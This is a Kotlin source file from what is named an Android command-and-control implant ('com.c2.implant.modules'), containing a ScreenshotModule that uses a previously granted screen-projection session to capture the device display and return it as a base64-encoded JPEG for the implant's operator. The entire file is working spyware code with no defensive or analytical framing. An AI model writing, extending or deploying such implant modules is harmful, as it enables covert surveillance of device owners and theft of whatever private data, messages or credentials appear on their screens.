package com.c2.implant.modules

import android.content.Context
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.media.Image
import android.media.ImageReader
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import kotlinx.serialization.json.*
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class ScreenshotModule : Module {
    override val name = "screenshot"

    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        val projection = ProjectionCache.projection
            ?: return buildJsonObject {
                put("status", "error")
                put("error", "no_projection_granted")
                put("hint", "start screen_stream once to grant projection")
            }

        val metrics = ctx.resources.displayMetrics
        val width = metrics.widthPixels
        val height = metrics.heightPixels
        val density = metrics.densityDpi

        val thread = HandlerThread("screenshot").apply { start() }
        val handler = Handler(thread.looper)
        val reader = ImageReader.newInstance(width, height,
            PixelFormat.RGBA_8888, 1)
        val latch = CountDownLatch(1)
        var jpegBytes: ByteArray? = null

        reader.setOnImageAvailableListener({ r ->
            val img = try { r.acquireLatestImage() } catch (_: Throwable) { null }
            if (img != null) {
                try {
                    jpegBytes = imageToJpeg(img, width, height, 85)
                } finally {
                    try { img.close() } catch (_: Throwable) {}
                }
            }
            latch.countDown()
        }, handler)

        try {
            val vd = projection.createVirtualDisplay(
                "c2-screenshot",
                width, height, density,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                reader.surface, null, handler)

            if (!latch.await(4, TimeUnit.SECONDS)) {
                try { vd.release() } catch (_: Throwable) {}
                return buildJsonObject {
                    put("status", "error")
                    put("error", "timeout_waiting_for_frame")
                }
            }
            try { vd.release() } catch (_: Throwable) {}
        } catch (t: Throwable) {
            return buildJsonObject {
                put("status", "error")
                put("error", "projection_failed:${t.message}")
            }
        } finally {
            try { reader.close() } catch (_: Throwable) {}
            try { thread.quitSafely() } catch (_: Throwable) {}
        }

        val bytes = jpegBytes
            ?: return buildJsonObject {
                put("status", "error")
                put("error", "no_frame_captured")
            }

        return buildJsonObject {
            put("status", "ok")
            put("format", "jpeg")
            put("width", width)
            put("height", height)
            put("size", bytes.size)
            put("data", Base64.encodeToString(bytes, Base64.NO_WRAP))
        }
    }

    private fun imageToJpeg(img: Image, w: Int, h: Int, quality: Int): ByteArray? {
        return try {
            val plane = img.planes[0]
            val rowStride = plane.rowStride
            val pixelStride = plane.pixelStride
            val rowPadding = rowStride - pixelStride * w
            val bmp = Bitmap.createBitmap(
                w + rowPadding / pixelStride, h, Bitmap.Config.ARGB_8888)
            bmp.copyPixelsFromBuffer(plane.buffer)
            val cropped = Bitmap.createBitmap(bmp, 0, 0, w, h)
            val baos = ByteArrayOutputStream()
            cropped.compress(Bitmap.CompressFormat.JPEG, quality, baos)
            try { bmp.recycle() } catch (_: Throwable) {}
            if (cropped !== bmp) try { cropped.recycle() } catch (_: Throwable) {}
            baos.toByteArray()
        } catch (_: Throwable) {
            null
        }
    }
}